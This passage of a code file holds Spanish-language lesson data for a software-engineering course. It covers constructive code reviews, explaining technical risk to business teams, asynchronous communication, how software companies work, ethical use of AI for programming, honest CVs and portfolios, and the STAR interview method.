      'Mandar capturas borrosas en lugar de texto copiable o esperar 5 horas bloqueado por vergüenza retrasa a todo el sprint. Regla práctica: investiga enfocado 30–45 min y luego pide ayuda en 1 solo mensaje autocontenido.',
  },

  'm61-l2-code-reviews-constructivos': {
    lessonId: 'm61-l2-code-reviews-constructivos',
    moduleCode: '6.1',
    plainLanguage:
      'Un Code Review es una conversación entre pares para cuidar el código del equipo, nunca un examen escolar ni un ataque personal: criticamos líneas y riesgos concretos, nunca a la persona que las escribió.',
    underTheHood:
      'Seguir guías como las de Google Engineering Practices implica separar comentarios bloqueantes (bugs, seguridad, N+1, falta de tests) de sugerencias opcionales (`nit:`), explicar el *por qué* técnico del cambio y proponer una alternativa concreta.',
    productionCase:
      'Señalar `"[Bloqueante] Aquí hay un patrón N+1 que hará 500 queries; podemos resolverlo con un JOIN"` mejora producción en minutos y enseña al autor; escribir `"Qué mal hecho está esto"` crea fricción y silencio en el equipo.',
    whyItBreaks:
      'Dos extremos rompen el Code Review: aprobar sin leer ("LGTM") dejando pasar bugs graves, o discutir gustos personales de estilo sin impacto real. Regla práctica: automatiza formato con linters y reserva tu revisión humana para lógica, claridad, casos borde y seguridad.',
  },

  'm61-l3-traducir-tecnico-negocio': {
    lessonId: 'm61-l3-traducir-tecnico-negocio',
    moduleCode: '6.1',
    plainLanguage:
      'Traducir riesgos técnicos a negocio significa cambiar jerga interna ("hacer `pg_upgrade` con reindexado WAL") por impacto real, tiempo, costo y opciones claras ("actualización de seguridad el domingo a las 3 AM, máx. 15 min, con respaldo verificado").',
    underTheHood:
      'Las áreas de producto, ventas y finanzas toman decisiones evaluando ingresos, riesgo operativo y plazos. Cuando conectas una deuda técnica con clientes afectados, horas perdidas o riesgo de caída, obtienes el respaldo que necesitas para hacer las cosas bien.',
    productionCase:
      'Pedir tiempo para "refactorizar deuda ciclomática" suele rechazarse; pedir 1 semana porque "elimina 4 incidentes de stock por semana y acelera 30% las entregas del trimestre" suele aprobarse de inmediato.',
    whyItBreaks:
      'Usar jerga defensiva o decir solo "por arquitectura no se puede" sin dar alternativas hace que negocio te vea como un obstáculo. Regla práctica: acompaña cada límite técnico con su impacto real y 1–2 opciones viables.',
  },

  'm61-l4-comunicacion-asincrona': {
    lessonId: 'm61-l4-comunicacion-asincrona',
    moduleCode: '6.1',
    plainLanguage:
      'La comunicación asíncrona efectiva permite que equipos en distintas zonas horarias o con horarios flexibles avancen sin bloquearse esperando una llamada de 10 minutos para cada duda.',
    underTheHood:
      'Cada mensaje asíncrono debe cerrar el ciclo en 1 solo viaje (*round-trip*): incluir contexto completo, propuesta recomendada, opciones con trade-offs y una fecha límite clara ("si no hay objeciones antes de mañana 12:00, avanzamos con A").',
    productionCase:
      'Escribir solo "Hola, ¿tienes 5 minutos?" a alguien 6 horas adelante desperdicia un día entero; enviar el contexto completo + propuesta en un mensaje desbloquea el PR antes de que tú te sientes al día siguiente.',
    whyItBreaks:
      'El antipatrón "No Hello" y los mensajes fragmentados en 8 líneas sueltas interrumpen constantemente y retrasan decisiones simples. Regla práctica: escribe propuestas claras en un solo mensaje con decisión sugerida y plazo.',
  },

  // === 6.4 Ética, Negocio y Empleabilidad (4/4) ===
  'm64-l1-como-funciona-empresa-software': {
    lessonId: 'm64-l1-como-funciona-empresa-software',
    moduleCode: '6.4',
    plainLanguage:
      'Una empresa de software funciona como un engranaje donde Producto define qué problema resolver, Ingeniería lo construye confiable, Soporte escucha dónde duele a los usuarios y Ventas/Marketing traen clientes que sostienen todo el equipo.',
    underTheHood:
      'El código es un medio para generar valor y sostenibilidad económica, no un fin en sí mismo. Los ingenieros que entienden las métricas del negocio (retención, tickets de soporte, conversión, costo de infraestructura) priorizan mejoras con impacto multiplicador.',
    productionCase:
      'Dedicar 2 días a arreglar un paso confuso del cobro que genera 30 tickets diarios en Soporte ahorra decenas de horas operativas y frena cancelaciones mucho más que pulir un archivo interno invisible.',
    whyItBreaks:
      'Trabajar en un silo ignorando a Soporte y Producto hace que el equipo construya funciones elegantes que nadie necesita. Regla práctica: conversa periódicamente con Producto y Soporte para saber qué frustra hoy a los usuarios reales.',
  },

  'm64-l2-uso-etico-ia-programar': {
    lessonId: 'm64-l2-uso-etico-ia-programar',
    moduleCode: '6.4',
    plainLanguage:
      'Usar IA para programar es como usar piloto automático con las manos en el volante: te da velocidad enorme, pero tú sigues siendo 100% responsable de entender, verificar y responder por cada línea que subes a producción.',
    underTheHood:
      'Los LLMs pueden alucinar librerías inexistentes (*slopsquatting*), introducir bugs sutiles en casos borde o reproducir patrones inseguros (SQLi, bypass de roles). Además, pegar código propietario, secretos o datos personales (PII) en herramientas públicas viola acuerdos de confidencialidad y leyes de privacidad.',
    productionCase:
      'Anonimizar un CSV con 5 filas sintéticas para depurar con IA y luego revisar la regex línea por línea + escribir 3 tests de casos borde combina velocidad moderna con rigor ético y seguridad.',
    whyItBreaks:
      'Abrir un PR de 300 líneas generadas por IA sin poder explicar cómo funciona la línea 84 destruye tu credibilidad en Code Review y mete vulnerabilidades en producción. Regla práctica: nunca subas código que no puedas explicar, nunca pegues PII/secretos en chats públicos y prueba siempre casos borde.',
  },

  'm64-l3-cv-honesto-portafolio': {
    lessonId: 'm64-l3-cv-honesto-portafolio',
    moduleCode: '6.4',
    plainLanguage:
      'Tu CV y portafolio son la prueba real de lo que sabes construir: valen mucho más 6 herramientas bien dominadas con 2–3 proyectos desplegados y verificables que una lista inflada de 25 tecnologías que solo viste de paso.',
    underTheHood:
      'Los reclutadores escanean un CV en ~15 segundos buscando impacto concreto ("reduje la latencia de 4.8s a 140 ms añadiendo índices") y los entrevistadores técnicos profundizan en cualquier palabra clave que hayas listado. Un solo punto exagerado siembra duda sobre todo tu perfil.',
    productionCase:
      'Presentar 2–3 proyectos propios con URL HTTPS viva, README con diagrama/decisiones, código limpio y tests pasando en GitHub te da tema sólido para liderar la conversación técnica en cualquier entrevista.',
    whyItBreaks:
      'Poner barras de porcentaje arbitrarias ("Python 90%") o listar tecnologías que no puedes defender en vivo hace caer la entrevista en los primeros 5 minutos. Regla práctica: lista solo lo que puedes usar en vivo y respalda cada habilidad con evidencia verificable.',
  },

  'm64-l4-entrevistas-metodo-star': {
    lessonId: 'm64-l4-entrevistas-metodo-star',
    moduleCode: '6.4',
    plainLanguage:
      'El Método STAR (**S**ituación, **T**area, **A**cción, **R**esultado) es una plantilla de 90 segundos para contar tus logros y bugs resueltos con claridad, demostrando exactamente qué hiciste TÚ y qué impacto medible lograste.',
    underTheHood:
      'Las entrevistas conductuales predicen tu comportamiento futuro a partir de hechos pasados específicos. Estructurar tus historias en S (contexto breve) → T (tu responsabilidad) → A (decisiones técnicas concretas en primera persona) → R (número o aprendizaje verificable) evita divagar.',
    productionCase:
      'En vez de decir "arreglamos un fallo de base de datos entre todos", cuentas: "El checkout tardaba 4.8s (S); debía aislar la causa sin frenar ventas (T); analicé logs/`EXPLAIN`, hice rollback y creé índice `CONCURRENTLY` (A); bajamos a 140 ms y agregamos check en CI (R)".',
    whyItBreaks:
      'Hablar en generalidades sin ejemplos reales, extenderse 10 minutos sin aterrizar el resultado o culpar a excompañeros son las causas principales de rechazo conductual. Regla práctica: prepara y ensaya en voz alta 3–4 historias STAR propias (bug complejo, desacuerdo técnico, entrega bajo presión y aprendizaje de un error).',
  },
};
